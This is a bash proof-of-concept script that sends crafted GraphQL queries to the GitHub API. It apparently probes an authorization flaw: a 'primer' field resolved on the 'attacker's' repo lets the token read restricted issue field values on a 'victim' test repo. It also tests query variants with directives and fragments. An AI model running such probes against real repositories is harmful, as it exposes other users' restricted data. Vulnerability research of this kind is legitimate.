#!/usr/bin/env bash
set +e
API=https://api.github.com
gqlv() { local label="$1"; local q="$2"; local v="$3"
  printf '%s\n' "===== GQL $label ====="
  python3 - "$q" "$v" <<'PY'
import json,sys
json.dump({"query":sys.argv[1],"variables":json.loads(sys.argv[2])}, open("/tmp/q.json","w"))
PY
  printf -- '-- request:\n'; cat /tmp/q.json; printf '\n\n-- response:\n'
  curl -s -D - -w '\nHTTP_STATUS:%{http_code}\n' -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' -X POST "$API/graphql" --data-binary @/tmp/q.json
  printf '%s\n' "===== END GQL $label ====="; }
gql() { gqlv "$1" "$2" '{}'; }

echo "############ I0 ############"
gql I0 '{viewer{login databaseId}}'

echo "############ G4  THE INDEPENDENT-OWNER CONTROL, done from the primer side ############"
echo "#### G4u = CONTROL: read the victim rows with NO primer anywhere"
gql G4u '{b:repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldDateValue{value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}'
echo "#### G4 = TEST: the primer is resolved on an issue in the ATTACKER'S OWN repo (toofikz2/if-actor-probe#1),"
echo "####      the ONLY repository this installation token is installed on. Nothing in the primer touches tooforg."
gql G4 '{a:repository(owner:"toofikz2",name:"if-actor-probe"){issue(number:1){viewerCanSetFields viewerCanUpdateMetadata}} b:repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldDateValue{value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}'
echo "#### G4n = the same primer object, victim read placed on a SECOND victim issue too"
gql G4n '{a:repository(owner:"toofikz2",name:"if-actor-probe"){issue(number:1){viewerCanSetFields}} b:repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount}}} c:repository(owner:"tooforg",name:"public-test-repo"){issue(number:168){issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldSingleSelectValue{id name field{__typename ... on IssueFieldSingleSelect{name visibility}}}}}}}}'
echo "#### G4rev = ORDER CHECK: primer on the attacker repo placed AFTER the victim read"
gql G4rev '{b:repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){issueFieldValues(first:20){totalCount}}} a:repository(owner:"toofikz2",name:"if-actor-probe"){issue(number:1){viewerCanSetFields}}}'

echo "############ D  representation axis, done properly this time ############"
echo "#### D1on = @include(if:true) on the primer"
gqlv D1on 'query($on:Boolean!){repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields @include(if:$on) issueFieldValues(first:20){totalCount}}}}' '{"on":true}'
echo "#### D1off = @include(if:false) -- the primer is in the document TEXT but must not be resolved"
gqlv D1off 'query($on:Boolean!){repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields @include(if:$on) issueFieldValues(first:20){totalCount}}}}' '{"on":false}'
echo "#### D3 = @skip(if:true) on the primer"
gqlv D3 'query($s:Boolean!){repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){viewerCanSetFields @skip(if:$s) issueFieldValues(first:20){totalCount}}}}' '{"s":true}'
echo "#### D4 = nested fragment spread carrying the primer"
gql D4 '{repository(owner:"tooforg",name:"public-test-repo"){issue(number:167){...Outer issueFieldValues(first:20){totalCount}}}} fragment Outer on Issue{...Inner} fragment Inner on Issue{viewerCanSetFields}'
echo "#### D5 = named operation + variables for the issue number, primer via inline fragment on Node"
gqlv D5 'query($n:Int!){repository(owner:"tooforg",name:"public-test-repo"){issue(number:$n){... on Issue{viewerCanUpdateMetadata} issueFieldValues(first:20){totalCount}}}}' '{"n":167}'

echo "############ DONE ROUND 7 ############"
